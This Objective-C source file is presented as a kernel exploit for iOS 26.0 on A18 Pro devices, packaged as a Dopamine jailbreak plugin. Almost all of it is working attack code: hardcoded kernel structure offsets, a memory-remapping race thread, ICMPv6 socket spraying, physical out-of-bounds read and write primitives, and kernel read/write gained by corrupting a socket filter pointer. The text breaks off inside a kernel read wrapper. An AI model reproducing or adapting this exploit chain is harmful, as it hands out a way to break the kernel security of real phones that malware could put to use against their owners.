//
//  silentIO.m — DarkSword pe_v2 kernel exploit (A18 Pro)
//
//  Dopamine kernel-type exploit bundle: TOCTOU race → ICMPv6 socket
//  corruption → early kernel r/w → kernel_base discovery.
//
//  Target: A18 Pro (t8140), iOS 26.0 (xnu-12377), ARM64
//
//  Ported from: d1y/cyanide-ios kexploit_opa334.m (pe_v2 path)
//  Offsets: W0lfSword verified values for xnu-12377 (2026-08-31)
//

#import <Foundation/Foundation.h>
#import <mach/mach.h>
#import <mach-o/dyld.h>
#import <sys/socket.h>
#import <sys/uio.h>
#import <sys/syscall.h>
#import <sys/utsname.h>
#import <pthread.h>
#import <fcntl.h>
#import <unistd.h>
#import <errno.h>
#import <setjmp.h>
#import <IOSurface/IOSurfaceRef.h>

typedef mach_port_t fileport_t;
int fileport_makeport(int fd, fileport_t *portnamep);
int fileport_makefd(fileport_t port);

// ===== Private API forward declarations =====

void IOSurfacePrefetchPages(IOSurfaceRef surface);

kern_return_t mach_vm_map(vm_map_t target_task, mach_vm_address_t *address,
                          mach_vm_size_t size, mach_vm_offset_t mask, int flags,
                          mem_entry_name_port_t object,
                          memory_object_offset_t offset, boolean_t copy,
                          vm_prot_t cur_protection, vm_prot_t max_protection,
                          vm_inherit_t inheritance);
kern_return_t mach_vm_allocate(vm_map_t target, mach_vm_address_t *address,
                               mach_vm_size_t size, int flags);
kern_return_t mach_vm_deallocate(vm_map_t target, mach_vm_address_t address,
                                 mach_vm_size_t size);

// ===== Protocol constants =====

#define IPPROTO_ICMPV6 58
#define ICMP6_FILTER   18

// ===== xnu proc_info =====

#define PROC_PIDFILEPORTSOCKETINFO     3
#define PROC_INFO_CALL_PIDFILEPORTINFO 0x6

// ===== OOB parameters =====

#define OOB_OFFSET    0x100
#define OOB_SIZE      0xf00
#define OOB_PAGES_NUM 2

// ===== Early KRW length (sizeof struct icmp6_filter = 32) =====

#define EARLY_KRW_LENGTH 32

// ===== pe_v2 tuning constants =====

#define FAST_SOCKET_PORTS_MAX          32768
#define FAST_TARGET_GENCNT_MAX         256
#define RELEASE_PACE_EVERY             512
#define RELEASE_PACE_US                1000
#define WIRED_DEALLOC_PACE_EVERY       2048
#define WIRED_DEALLOC_PACE_US          1000
#define PE_V2_MIN_NEW_SOCKETS_PER_PAGE 128
#define PE_V2_MAX_FREED_WIRED_PER_MAPPING 64
#define PE_V2_MAX_MAPPING_RECYCLES     4
#define PE_V2_RECYCLE_WAIT_SECONDS     3
#define PHYSICAL_OOB_READ_RETRY_LIMIT  5
#define PHYSICAL_OOB_CORRUPT_RETRY_LIMIT 15
#define MAX_MLOCK                      4096

#define PE_V2_MAX_RETRIES              15
#define PE_V2_RETRY_SETTLE_SECONDS     2

#define PE_V2_RACE_INNER_CAP           80
#define PE_V2_RACE_INNER_BONUS         30
#define PE_V2_RACE_USLEEP              50

#define PE_V2_TARGETED_RESCAN_ROUNDS   5
#define PE_V2_TARGETED_RESCAN_DELAY_US 500000
#define PE_V2_FINAL_RESCAN_SETTLE_US   1000000

// ===== Kernel struct field offsets — iOS 26.0 (xnu-12377) =====
// Source: W0lfSword XPF-verified values (2026-08-31)

static uint64_t off_inpcb_inp_depend6_inp6_icmp6filt = 0x148;
static uint64_t off_inpcb_inp_depend6_inp6_chksum    = 0x150;
static uint64_t off_inpcb_inp_socket                  = 0x40;
static uint64_t off_socket_so_usecount                = 0x23c;
static uint64_t off_inpcb_inp_list_le_next            = 0x20;
static uint64_t off_inpcb_inp_pcbinfo                 = 0x38;
static uint64_t off_inpcbinfo_ipi_zone                = 0x68;
static uint64_t off_kalloc_type_view_kt_zv_zv_name    = 0x10;

// ===== Dopamine exploit plugin interface =====
// From BaseBin/libjailbreak/src/primitives_external.h + info.h

typedef struct {
    uint64_t unk;
    uint64_t x[29];
    uint64_t fp, lr, sp, pc;
    uint32_t cpsr;
    uint64_t other[70];
} kRegisterState;

typedef void (^kernel_map_accessor)(void *ptr);

struct kernel_primitives {
    int (*kreadbuf)(uint64_t kaddr, void *output, size_t size);
    int (*kwritebuf)(uint64_t kaddr, const void *input, size_t size);
    int (*physreadbuf)(uint64_t physaddr, void *output, size_t size);
    int (*physwritebuf)(uint64_t physaddr, const void *input, size_t size);
    unsigned krwMinSafeReadSize;
    uint64_t (*kcall)(uint64_t func, int argc, const uint64_t *argv);
    void (*kexec)(kRegisterState *state);
    int (*kalloc_global)(uint64_t *addr, uint64_t size);
    int (*kalloc_local)(uint64_t *addr, uint64_t size);
    int (*kfree_global)(uint64_t addr, uint64_t size);
    int (*kmap)(uint64_t pa, uint64_t size, void **uaddr);
    int (*physaccess_mapped)(uint64_t pa, uint64_t size, kernel_map_accessor accessorBlock);
    uint64_t (*vtophys)(uint64_t ttep, uint64_t va);
    uint64_t (*phystokv)(uint64_t pa);
};

extern struct kernel_primitives gPrimitives;

struct system_info {
    struct { uint64_t slide; uint64_t staticBase; } kernelConstant;
};
extern struct system_info gSystemInfo;

// ===== Fatal error handling =====

static jmp_buf g_exploit_jmpbuf;

#define FAILURE(c) do {                                                  \
    printf("[-] FATAL %s:%d\n", __FUNCTION__, __LINE__);                 \
    fflush(stdout);                                                      \
    longjmp(g_exploit_jmpbuf, (c) ? (c) : 1);                           \
} while(0)

// ===== Utility functions =====

static inline bool is_kaddr_valid(uint64_t addr) {
    uint16_t top = (uint16_t)(addr >> 48);
    return top == 0xFFFF || top == 0xFFFE;
}

static void memset64(void *ptr, uint64_t val, size_t size) {
    uint8_t *p = ptr;
    for (uint64_t i = 0; i < size; i += sizeof(uint64_t)) {
        *(uint64_t *)&p[i] = val;
    }
}

#ifdef __arm64e__
static uint64_t __attribute__((naked)) __xpaci(uint64_t a) {
    asm(".long 0xDAC143E0"); // XPACI X0
    asm("ret");
}
#else
#define __xpaci(x) (x)
#endif

// ===== Globals =====

static uint64_t g_kernel_base  = 0;
static uint64_t g_kernel_slide = 0;

static int readFd  = -1;
static int writeFd = -1;

static int highestSuccessIdx = 0;
static int successReadCount  = 0;
static uint64_t totalRaceCount = 0;
static struct iovec iov;
static uint64_t randomMarker;
static uint64_t wiredPageMarker;
static mach_port_t pcObject       = MACH_PORT_NULL;
static mach_vm_address_t pcAddress = 0;
static mach_vm_size_t pcSize;

static NSMutableArray<NSNumber *> *socketPorts;
static NSMutableArray<NSNumber *> *socketPcbIds;
#define GETSOCKOPT_READ_LEN 32
static void *getsockoptReadData = NULL;

static bool fastSocketMode = false;
static mach_port_t fastSocketPorts[FAST_SOCKET_PORTS_MAX];
static uint64_t fastSocketPcbIds[FAST_SOCKET_PORTS_MAX];
static uint64_t fastSocketPortsCount = 0;
static uint64_t fastTargetInpGencntList[FAST_TARGET_GENCNT_MAX];
static int fastTargetInpGencntCount = 0;

static volatile uint8_t goSync         = 0;
static volatile uint8_t raceSync       = 0;
static volatile uint8_t freeThreadStart = 0;
static volatile mach_vm_address_t freeTarget     = 0;
static volatile mach_vm_size_t    freeTargetSize = 0;
static volatile mem_entry_name_port_t     targetObject       = MACH_PORT_NULL;
static volatile memory_object_offset_t    targetObjectOffset = 0;
static uint64_t freeThreadMapFailureCount = 0;

static struct {
    uint64_t address;
    IOSurfaceRef surface;
} gMlockDict[MAX_MLOCK];
static int gMlockDictCount = 0;

static int controlSocket    = -1;
static int rwSocket         = -1;
static uint64_t controlSocketPcb = 0;
static uint64_t rwSocketPcb      = 0;
static uint8_t controlData[EARLY_KRW_LENGTH];

#define TARGET_FILE_SIZE (PAGE_SIZE * 0x2)
static void *default_file_content;
static char executablePath[1024];
static const char *executableName;

#define MAX_PROCESS_MARKERS    8
#define PROCESS_MARKER_MAX_LEN 64
static char processMarkers[MAX_PROCESS_MARKERS][PROCESS_MARKER_MAX_LEN];
static size_t processMarkerCount = 0;
static char guestExecutableName[PROCESS_MARKER_MAX_LEN];
static char kernelProcessName[PROCESS_MARKER_MAX_LEN];
static char hostExecutableName[PROCESS_MARKER_MAX_LEN];

static pthread_t freeThread;
static bool freeThreadCreated = false;
static pthread_mutex_t krwLock = PTHREAD_MUTEX_INITIALIZER;

// ===== Forward declarations =====

static void sockets_release(NSMutableArray *ports, NSMutableArray *pcbIds);
static void sockets_release_fast(void);
static void surface_munlock_all(void);
static void set_target_kaddr(uint64_t where);
static void early_kread(uint64_t where, void *read_buf, size_t size);
static uint64_t early_kread64(uint64_t where);
static void early_kwrite64(uint64_t where, uint64_t what);
static void early_kwrite32bytes(uint64_t where, uint8_t writeBuf[EARLY_KRW_LENGTH]);

// ===== IOSurface mlock/munlock =====

static IOSurfaceRef create_surface_with_address(uint64_t address, uint64_t size) {
    IOSurfaceRef surface = IOSurfaceCreate((__bridge CFDictionaryRef)@{
        @"IOSurfaceAddress"   : @(address),
        @"IOSurfaceAllocSize" : @(size)
    });
    if (surface)
        IOSurfacePrefetchPages(surface);
    return surface;
}

static void surface_mlock(uint64_t address, uint64_t size) {
    IOSurfaceRef surface = create_surface_with_address(address, size);
    if (surface && gMlockDictCount < MAX_MLOCK) {
        gMlockDict[gMlockDictCount].address = address;
        gMlockDict[gMlockDictCount].surface = surface;
        gMlockDictCount++;
    }
}

static void surface_munlock(uint64_t address, uint64_t size) {
    (void)size;
    for (int i = 0; i < gMlockDictCount; i++) {
        if (gMlockDict[i].address == address && gMlockDict[i].surface) {
            CFRelease(gMlockDict[i].surface);
            gMlockDict[i] = gMlockDict[--gMlockDictCount];
            memset(&gMlockDict[gMlockDictCount], 0, sizeof(gMlockDict[gMlockDictCount]));
            return;
        }
    }
}

static void surface_munlock_all(void) {
    while (gMlockDictCount > 0) {
        int idx = gMlockDictCount - 1;
        if (gMlockDict[idx].surface)
            CFRelease(gMlockDict[idx].surface);
        memset(&gMlockDict[idx], 0, sizeof(gMlockDict[idx]));
        gMlockDictCount--;
    }
}

// ===== Cleanup =====

static void kexploit_preflight_cleanup(void) {
    if (freeThreadCreated) {
        freeThreadStart = 1;
        goSync = 1;
        raceSync = 1;
        usleep(10000);
        goSync = 0;
        raceSync = 1;
        pthread_join(freeThread, NULL);
        freeThreadCreated = false;
    }

    sockets_release_fast();
    fastSocketMode = false;
    fastTargetInpGencntCount = 0;
    memset(fastTargetInpGencntList, 0, sizeof(fastTargetInpGencntList));

    if (socketPorts && socketPcbIds)
        sockets_release(socketPorts, socketPcbIds);
    socketPorts = nil;
    socketPcbIds = nil;

    surface_munlock_all();

    if (pcAddress && pcSize) {
        mach_vm_deallocate(mach_task_self(), pcAddress, pcSize);
        pcAddress = 0;
        pcSize = 0;
    }
    if (pcObject != MACH_PORT_NULL) {
        mach_port_deallocate(mach_task_self(), pcObject);
        pcObject = MACH_PORT_NULL;
    }

    if (readFd >= 0)  { close(readFd);  readFd  = -1; }
    if (writeFd >= 0) { close(writeFd); writeFd = -1; }
    if (controlSocket >= 0) { close(controlSocket); controlSocket = -1; }
    if (rwSocket >= 0)      { close(rwSocket);      rwSocket      = -1; }

    if (getsockoptReadData) { free(getsockoptReadData); getsockoptReadData = NULL; }
    if (default_file_content) { free(default_file_content); default_file_content = NULL; }

    highestSuccessIdx = 0;
    successReadCount  = 0;
    pcSize = 0;
    controlSocketPcb = 0;
    rwSocketPcb      = 0;
    memset(controlData, 0, sizeof(controlData));
    goSync = 0;
    raceSync = 0;
    freeThreadStart = 0;
    freeTarget = 0;
    freeTargetSize = 0;
    targetObject = MACH_PORT_NULL;
    targetObjectOffset = 0;
    freeThreadMapFailureCount = 0;
}

// ===== Init helpers =====

static void init_globals(void) {
    kexploit_preflight_cleanup();
    socketPorts  = [NSMutableArray new];
    socketPcbIds = [NSMutableArray new];
    getsockoptReadData  = calloc(1, GETSOCKOPT_READ_LEN);
    randomMarker     = (uint64_t)arc4random() << 32 | arc4random();
    wiredPageMarker  = (uint64_t)arc4random() << 32 | arc4random();
    default_file_content = calloc(1, TARGET_FILE_SIZE);
    memset64(default_file_content, randomMarker, TARGET_FILE_SIZE);
    memset(gMlockDict, 0, sizeof(gMlockDict));
    gMlockDictCount = 0;
}

static void create_target_file(const char *path) {
    FILE *f = fopen(path, "w");
    fwrite(default_file_content, 1, TARGET_FILE_SIZE, f);
    fclose(f);
}

static void init_target_file(void) {
    char *read_file_path  = calloc(1, 1024);
    char *write_file_path = calloc(1, 1024);
    confstr(_CS_DARWIN_USER_TEMP_DIR, read_file_path,  1024);
    confstr(_CS_DARWIN_USER_TEMP_DIR, write_file_path, 1024);

    char rfn[100], wfn[100];
    snprintf(rfn, 100, "/%u", arc4random());
    snprintf(wfn, 100, "/%u", arc4random());
    strcat(read_file_path, rfn);
    strcat(write_file_path, wfn);

    create_target_file(read_file_path);
    create_target_file(write_file_path);

    readFd  = open(read_file_path,  O_RDWR);
    writeFd = open(write_file_path, O_RDWR);
    printf("[+] readFd: %d\n", readFd);
    printf("[+] writeFd: %d\n", writeFd);

    remove(read_file_path);
    remove(write_file_path);
    fcntl(readFd,  F_NOCACHE, 1);
    fcntl(writeFd, F_NOCACHE, 1);
    free(read_file_path);
    free(write_file_path);
}

// ===== Process markers =====

static void add_process_marker(const char *marker) {
    if (!marker || marker[0] == '\0') return;
    size_t len = strnlen(marker, PROCESS_MARKER_MAX_LEN - 1);
    if (len == 0) return;
    for (size_t i = 0; i < processMarkerCount; i++) {
        if (strncmp(processMarkers[i], marker, PROCESS_MARKER_MAX_LEN) == 0)
            return;
    }
    if (processMarkerCount >= MAX_PROCESS_MARKERS) return;
    memset(processMarkers[processMarkerCount], 0, PROCESS_MARKER_MAX_LEN);
    memcpy(processMarkers[processMarkerCount], marker, len);
    processMarkerCount++;
}

static void add_process_marker_variants(const char *marker) {
    add_process_marker(marker);
    size_t len = strnlen(marker ?: "", PROCESS_MARKER_MAX_LEN - 1);
    if (len > 15) {
        char truncated[16] = {0};
        memcpy(truncated, marker, 15);
        add_process_marker(truncated);
    }
}

static void init_process_markers(void) {
    memset(processMarkers, 0, sizeof(processMarkers));
    memset(guestExecutableName, 0, sizeof(guestExecutableName));
    memset(kernelProcessName, 0, sizeof(kernelProcessName));
    memset(hostExecutableName, 0, sizeof(hostExecutableName));
    processMarkerCount = 0;

    uint32_t sz = sizeof(executablePath);
    if (_NSGetExecutablePath(executablePath, &sz) != 0)
        executablePath[0] = '\0';

    const char *guestName = executablePath[0] ? strrchr(executablePath, '/') : NULL;
    guestName = guestName ? guestName + 1 : executablePath;
    if (guestName && guestName[0]) {
        snprintf(guestExecutableName, sizeof(guestExecutableName), "%s", guestName);
        executableName = guestExecutableName;
    }

    NSString *processName = [NSProcessInfo processInfo].processName;
    if (processName.length > 0)
        snprintf(hostExecutableName, sizeof(hostExecutableName), "%s", processName.UTF8String);

    const char *progName = getprogname();
    if (progName && progName[0])
        snprintf(kernelProcessName, sizeof(kernelProcessName), "%s", progName);

    add_process_marker_variants(guestExecutableName);
    add_process_marker_variants(kernelProcessName);
    add_process_marker_variants(hostExecutableName);

    printf("[i] process markers: guest='%s' host='%s' kernel='%s'\n",
           guestExecutableName[0] ? guestExecutableName : "(unknown)",
           hostExecutableName[0]  ? hostExecutableName  : "(unknown)",
           kernelProcessName[0]   ? kernelProcessName   : "(unknown)");
    for (size_t i = 0; i < processMarkerCount; i++)
        printf("[i] marker[%zu]=%s\n", i, processMarkers[i]);
}

// ===== Free thread (TOCTOU race partner) =====

static void *free_thread_func(void *arg) {
    while (freeThreadStart == 0)
        ;

    while (goSync == 0)
        ;

    while (goSync != 0) {
        while (raceSync == 0)
            ;

        mach_vm_address_t ft = freeTarget;
        mach_vm_size_t ftSize = freeTargetSize;
        mach_port_t currentTargetObject = targetObject;
        memory_object_offset_t currentTargetObjectOffset = targetObjectOffset;
        if (currentTargetObject == MACH_PORT_NULL || ft == 0 || ftSize == 0) {
            raceSync = 0;
            continue;
        }

        mach_vm_address_t addr = ft;
        kern_return_t kr =
            mach_vm_map(mach_task_self(), &addr, ftSize, 0,
                        VM_FLAGS_FIXED | VM_FLAGS_OVERWRITE, currentTargetObject,
                        currentTargetObjectOffset, 0, VM_PROT_DEFAULT,
                        VM_PROT_DEFAULT, VM_INHERIT_NONE);

        if (kr != KERN_SUCCESS) {
            freeThreadMapFailureCount++;
            if ((freeThreadMapFailureCount & 0xff) == 1) {
                printf("[-] free_thread: mach_vm_map race miss: kr=%#x\n", kr);
            }
            raceSync = 0;
            continue;
        }
        raceSync = 0;
    }
    return NULL;
}

// ===== Socket spray =====

static fileport_t spray_socket(NSMutableArray *ports, NSMutableArray *pcbIds) {
    pthread_set_qos_class_self_np(QOS_CLASS_BACKGROUND, 0);
    int fd = socket(AF_INET6, SOCK_DGRAM, IPPROTO_ICMPV6);
    if (fd == -1) {
        printf("[-] socket create failed\n");
        return fd;
    }
    pthread_set_qos_class_self_np(QOS_CLASS_USER_INITIATED, 0);

    fileport_t port = 0;
    fileport_makeport(fd, &port);
    close(fd);

    static uint8_t socketInfo[0x400];
    memset(socketInfo, 0, sizeof(socketInfo));
    errno = 0;
    int r = syscall(SYS_proc_info, PROC_INFO_CALL_PIDFILEPORTINFO, getpid(),
                    PROC_PIDFILEPORTSOCKETINFO, port, socketInfo, sizeof(socketInfo));
    if (r < (int)(0x110 + sizeof(uint64_t))) {
        printf("[-] spray_socket: proc_info failed res=%d errno=%d\n", r, errno);
        mach_port_deallocate(mach_task_self(), port);
        return (fileport_t)-1;
    }
    uint64_t inp_gencnt = *(uint64_t *)(socketInfo + 0x110);

    [ports addObject:@(port)];
    [pcbIds addObject:@(inp_gencnt)];
    return port;
}

static void sockets_release(NSMutableArray *ports, NSMutableArray *pcbIds) {
    uint64_t released = 0;
    while (ports.lastObject) {
        mach_port_deallocate(mach_task_self(),
                             ((NSNumber *)ports.lastObject).unsignedIntValue);
        [ports removeLastObject];
        [pcbIds removeLastObject];
        released++;
        if ((released % RELEASE_PACE_EVERY) == 0)
            usleep(RELEASE_PACE_US);
    }
}

static fileport_t spray_socket_fast(void) {
    if (fastSocketPortsCount >= FAST_SOCKET_PORTS_MAX)
        return (fileport_t)-1;

    pthread_set_qos_class_self_np(QOS_CLASS_BACKGROUND, 0);
    int fd = socket(AF_INET6, SOCK_DGRAM, IPPROTO_ICMPV6);
    pthread_set_qos_class_self_np(QOS_CLASS_USER_INITIATED, 0);
    if (fd == -1) return (fileport_t)-1;

    fileport_t port = 0;
    int fpmRes = fileport_makeport(fd, &port);
    close(fd);
    if (port == 0) {
        printf("[-] spray_socket_fast: fileport_makeport failed res=%d errno=%d\n",
               fpmRes, errno);
        return (fileport_t)-1;
    }

    static uint8_t socketInfo[0x400];
    memset(socketInfo, 0, sizeof(socketInfo));
    errno = 0;
    int r = syscall(SYS_proc_info, PROC_INFO_CALL_PIDFILEPORTINFO, getpid(),
                    PROC_PIDFILEPORTSOCKETINFO, port, socketInfo, sizeof(socketInfo));
    if (r < (int)(0x110 + sizeof(uint64_t))) {
        printf("[-] spray_socket_fast: proc_info failed res=%d errno=%d\n", r, errno);
        mach_port_deallocate(mach_task_self(), port);
        return (fileport_t)-1;
    }

    fastSocketPorts[fastSocketPortsCount]  = port;
    fastSocketPcbIds[fastSocketPortsCount] = *(uint64_t *)(socketInfo + 0x110);
    fastSocketPortsCount++;
    return port;
}

static void sockets_release_fast(void) {
    for (uint64_t i = 0; i < fastSocketPortsCount; i++) {
        if (fastSocketPorts[i] != MACH_PORT_NULL)
            mach_port_deallocate(mach_task_self(), fastSocketPorts[i]);
        if (((i + 1) % RELEASE_PACE_EVERY) == 0)
            usleep(RELEASE_PACE_US);
    }
    memset(fastSocketPorts,  0, sizeof(fastSocketPorts));
    memset(fastSocketPcbIds, 0, sizeof(fastSocketPcbIds));
    fastSocketPortsCount = 0;
}

static bool preflight_socket_spray_fast(void) {
    if (fastSocketPortsCount != 0) return true;
    mach_port_t port = spray_socket_fast();
    if (port == (mach_port_t)-1) return false;
    sockets_release_fast();
    return true;
}

static uint64_t active_socket_count(void) {
    return fastSocketMode ? fastSocketPortsCount : socketPorts.count;
}

static mach_port_t active_socket_port(uint64_t idx) {
    if (fastSocketMode) return fastSocketPorts[idx];
    return (mach_port_t)socketPorts[(NSUInteger)idx].unsignedLongLongValue;
}

static void active_socket_leak_port(uint64_t idx) {
    if (fastSocketMode && idx < fastSocketPortsCount &&
        fastSocketPorts[idx] != MACH_PORT_NULL) {
        printf("[KRW] leaking suspect socket idx=%llu\n", idx);
        fastSocketPorts[idx] = MACH_PORT_NULL;
    }
}

static uint64_t active_socket_pcb_id(uint64_t idx) {
    if (fastSocketMode) return fastSocketPcbIds[idx];
    return socketPcbIds[(NSUInteger)idx].unsignedLongLongValue;
}

static bool target_gencnt_seen_or_add(uint64_t targetInpGencnt,
                                      NSMutableArray *targetInpGencntList) {
    if (!fastSocketMode) {
        if ([targetInpGencntList containsObject:@(targetInpGencnt)])
            return true;
        [targetInpGencntList addObject:@(targetInpGencnt)];
        return false;
    }
    for (int i = 0; i < fastTargetInpGencntCount; i++) {
        if (fastTargetInpGencntList[i] == targetInpGencnt) return true;
    }
    if (fastTargetInpGencntCount >= FAST_TARGET_GENCNT_MAX) return true;
    fastTargetInpGencntList[fastTargetInpGencntCount++] = targetInpGencnt;
    return false;
}

// ===== Physical contiguous mapping =====

static void create_physically_contiguous_mapping(mach_port_t *port,
                                                  mach_vm_address_t *address,
                                                  mach_vm_size_t size) {
    NSDictionary *params = @{
        (__bridge id)kIOSurfaceAllocSize : @(size),
        @"IOSurfaceMemoryRegion" : @"PurpleGfxMem",
    };
    IOSurfaceRef surface = IOSurfaceCreate((__bridge CFDictionaryRef)params);
    if (!surface) {
        printf("[-] Failed to create IOSurface for contiguous mapping\n");
        FAILURE(0);
    }

    void *physAddr = IOSurfaceGetBaseAddress(surface);
    printf("[+] physicalMappingAddress: %p\n", physAddr);

    mach_port_t memoryObject;
    kern_return_t kr = mach_make_memory_entry_64(
        mach_task_self(), &size, (mach_vm_address_t)physAddr,
        VM_PROT_DEFAULT, &memoryObject, 0);
    if (kr != KERN_SUCCESS || memoryObject == MACH_PORT_NULL) {
        printf("[-] mach_make_memory_entry_64 failed: kr=%#x\n", kr);
        FAILURE(0);
    }

    mach_vm_address_t newAddr;
    kr = mach_vm_map(mach_task_self(), &newAddr, size, 0,
                     VM_FLAGS_ANYWHERE | VM_FLAGS_RANDOM_ADDR, memoryObject, 0,
                     0, VM_PROT_DEFAULT, VM_PROT_DEFAULT, VM_INHERIT_NONE);
    if (kr != KERN_SUCCESS) {
        printf("[-] mach_vm_map for contiguous mapping failed: kr=%#x\n", kr);
        FAILURE(0);
    }

    CFRelease(surface);
    *port    = memoryObject;
    *address = newAddr;
}

static void initialize_physical_read_write(uint64_t contiguous_mapping_size) {
    pcSize = contiguous_mapping_size;
    create_physically_contiguous_mapping(&pcObject, &pcAddress, pcSize);
    printf("[+] pcObject: %u  pcAddress: %#llx\n", pcObject, pcAddress);
    memset64((void *)pcAddress, randomMarker, pcSize);
    freeTarget     = pcAddress;
    freeTargetSize = pcSize;
    freeThreadStart = 1;
    goSync = 1;
}

// ===== Physical OOB read/write primitives =====

static kern_return_t physical_oob_read_mo(mach_port_t memoryObject,
                                           mach_vm_offset_t memoryObjectOffset,
                                           mach_vm_size_t size,
                                           mach_vm_offset_t offset,
                                           void *buffer) {
    if (offset + size > 0x4000) {
        printf("[-] physical_oob_read_mo: request too large\n");
        FAILURE(0);
    }

    targetObject       = memoryObject;
    targetObjectOffset = memoryObjectOffset;
    iov.iov_base = (void *)(pcAddress + 0x3f00);
    iov.iov_len  = offset + size;
    *(uint64_t *)buffer = randomMarker;
    *(uint64_t *)(pcAddress + 0x3f00 + offset) = randomMarker;

    bool readRaceSucceeded = false;
    ssize_t w = 0;
    for (int tryIdx = 0; tryIdx < highestSuccessIdx + PE_V2_RACE_INNER_BONUS; tryIdx++) {
        totalRaceCount++;
        raceSync = 1;
        w = pwritev(readFd, &iov, 1, 0x3f00);
        while (raceSync == 1) ;

        mach_vm_address_t addr = pcAddress;
        kern_return_t kr =
            mach_vm_map(mach_task_self(), &addr, pcSize, 0,
                        VM_FLAGS_FIXED | VM_FLAGS_OVERWRITE, pcObject, 0, 0,
                        VM_PROT_DEFAULT, VM_PROT_DEFAULT, VM_INHERIT_NONE);
        if (kr != KERN_SUCCESS) {
            printf("[+] mach_vm_map failed in oob_read: %#x\n", kr);
            targetObject = 0;
            return kr;
        }
        if (w == -1) {
            ssize_t r = pread(readFd, buffer, size, 0x3f00 + offset);
            (void)r;
            uint64_t marker = *(uint64_t *)buffer;
            if (marker != randomMarker) {
                readRaceSucceeded = true;
                successReadCount++;
                if (tryIdx > highestSuccessIdx)
                    highestSuccessIdx = tryIdx;
                break;
            } else {
                usleep(1);
            }
        }
        if (tryIdx == PE_V2_RACE_INNER_CAP) break;
        usleep(PE_V2_RACE_USLEEP);
    }
    targetObject = 0;
    if (!readRaceSucceeded) return 1;
    return KERN_SUCCESS;
}

static kern_return_t physical_oob_read_mo_with_retry(
    mach_port_t memoryObject, mach_vm_offset_t memoryObjectOffset,
    mach_vm_size_t size, mach_vm_offset_t offset, void *buffer) {
    kern_return_t kr = KERN_FAILURE;
    for (unsigned attempt = 0; attempt < PHYSICAL_OOB_READ_RETRY_LIMIT; attempt++) {
        kr = physical_oob_read_mo(memoryObject, memoryObjectOffset, size, offset, buffer);
        if (kr == KERN_SUCCESS) return KERN_SUCCESS;
        usleep(2000);
    }
    printf("[-] physical_oob_read_mo_with_retry: giving up offset=%#llx\n",
           memoryObjectOffset);
    return kr == KERN_SUCCESS ? KERN_FAILURE : kr;
}

static void physical_oob_write_mo(mach_port_t memoryObject,
                                   mach_vm_offset_t memoryObjectOffset,
                                   mach_vm_size_t size,
                                   mach_vm_offset_t offset,
                                   void *buffer) {
    targetObject       = memoryObject;
    targetObjectOffset = memoryObjectOffset;
    iov.iov_base = (void *)(pcAddress + 0x3f00);
    iov.iov_len  = offset + size;

    pwrite(writeFd, buffer, size, 0x3f00 + offset);
    for (int tryIdx = 0; tryIdx < 40; tryIdx++) {
        raceSync = 1;
        preadv(writeFd, &iov, 1, 0x3f00);
        while (raceSync == 1) ;

        mach_vm_address_t addr = pcAddress;
        kern_return_t kr =
            mach_vm_map(mach_task_self(), &addr, pcSize, 0,
                        VM_FLAGS_FIXED | VM_FLAGS_OVERWRITE, pcObject, 0, 0,
                        VM_PROT_DEFAULT, VM_PROT_DEFAULT, VM_INHERIT_NONE);
        if (kr != KERN_SUCCESS) {
            printf("[-] mach_vm_map failed in oob_write: %#x\n", kr);
            targetObject = 0;
            return;
        }
    }
    targetObject = 0;
}

static void physical_oob_restore_candidate(mach_port_t memoryObject,
                                            mach_vm_offset_t memoryObjectOffset,
                                            void *originalPage) {
    if (!originalPage) return;
    printf("[KRW] restoring abandoned PCB candidate at offset=%#llx\n",
           memoryObjectOffset);
    for (unsigned attempt = 0; attempt < 3; attempt++) {
        physical_oob_write_mo(memoryObject, memoryObjectOffset, OOB_SIZE,
                              OOB_OFFSET, originalPage);
        usleep(100);
    }
    rwSocketPcb = 0;
}

// ===== Early KRW via corrupted ICMPv6 sockets =====

static void set_target_kaddr(uint64_t where) {
    memset(controlData, 0, EARLY_KRW_LENGTH);
    *(uint64_t *)controlData = where;
    int res = setsockopt(controlSocket, IPPROTO_ICMPV6, ICMP6_FILTER,
                         controlData, EARLY_KRW_LENGTH);
    if (res != 0) {
        printf("[-] setsockopt failed in set_target_kaddr\n");
        FAILURE(0);
    }
}

static void early_kread(uint64_t where, void *read_buf, size_t size) {
    if (!is_kaddr_valid(where)) {
        printf("[-] early_kread: invalid kaddr %#llx\n", where);
        FAILURE(0);
    }
    if (size > EARLY_KRW_LENGTH) {
        printf("[-] early_kread: size %zu > EARLY_KRW_LENGTH\n", size);
        FAILURE(0);
    }
    pthread_mutex_lock(&krwLock);
    set_target_kaddr(where);
    socklen_t read_data_length = (socklen_t)size;
    int res = getsockopt(rwSocket, IPPROTO_ICMPV6, ICMP6_FILTER,
                         read_buf, &read_data_length);
    if (res != 0) {
        printf("[-] getsockopt failed in early_kread\n");
        pthread_mutex_unlock(&krwLock);
        FAILURE(0);
    }
    pthread_mutex_unlock(&krwLock);
}

static uint64_t early_kread64(uint64_t where) {
    uint64_t value = 0;
    early_kread(where, &value, sizeof(value));
    return value;
}

static void early_kwrite32bytes(uint64_t where, uint8_t writeBuf[EARLY_KRW_LENGTH]) {
    pthread_mutex_lock(&krwLock);
    set_target_kaddr(where);
    int res = setsockopt(rwSocket, IPPROTO_ICMPV6, ICMP6_FILTER,
                         writeBuf, EARLY_KRW_LENGTH);
    if (res != 0) {
        printf("[-] setsockopt failed in early_kwrite32bytes\n");
        pthread_mutex_unlock(&krwLock);
        FAILURE(0);
    }
    pthread_mutex_unlock(&krwLock);
}

static void early_kwrite64(uint64_t where, uint64_t what) {
    uint8_t writeBuf[EARLY_KRW_LENGTH];
    early_kread(where, writeBuf, EARLY_KRW_LENGTH);
    *(uint64_t *)writeBuf = what;
    early_kwrite32bytes(where, writeBuf);
}

// ===== Dopamine kreadbuf/kwritebuf — safe wrappers (no longjmp) =====

static int ds_kreadbuf(uint64_t kaddr, void *output, size_t size) {
    uint8_t tmp[EARLY_KRW_LENGTH];
    uint8_t cd[EARLY_KRW_LENGTH];
    uint8_t *out = (uint8_t *)output;
    size_t done = 0;
    while (done < size) {
        size_t chunk = size - done;
        if (chunk > EARLY_KRW_LENGTH) chunk = EARLY_KRW_LENGTH;
        if (!is_kaddr_valid(kaddr + done)) return -1;
        pthread_mutex_lock(&krwLock);
        memset(cd, 0, EARLY_KRW_LENGTH);
        *(uint64_t *)cd = kaddr + done;
        if (setsockopt(controlSocket, IPPROTO_ICMPV6, ICMP6_FILTER,
                       cd, EARLY_KRW_LENGTH) != 0) {
            pthread_mutex_unlock(&krwLock);
            return -1;
        }
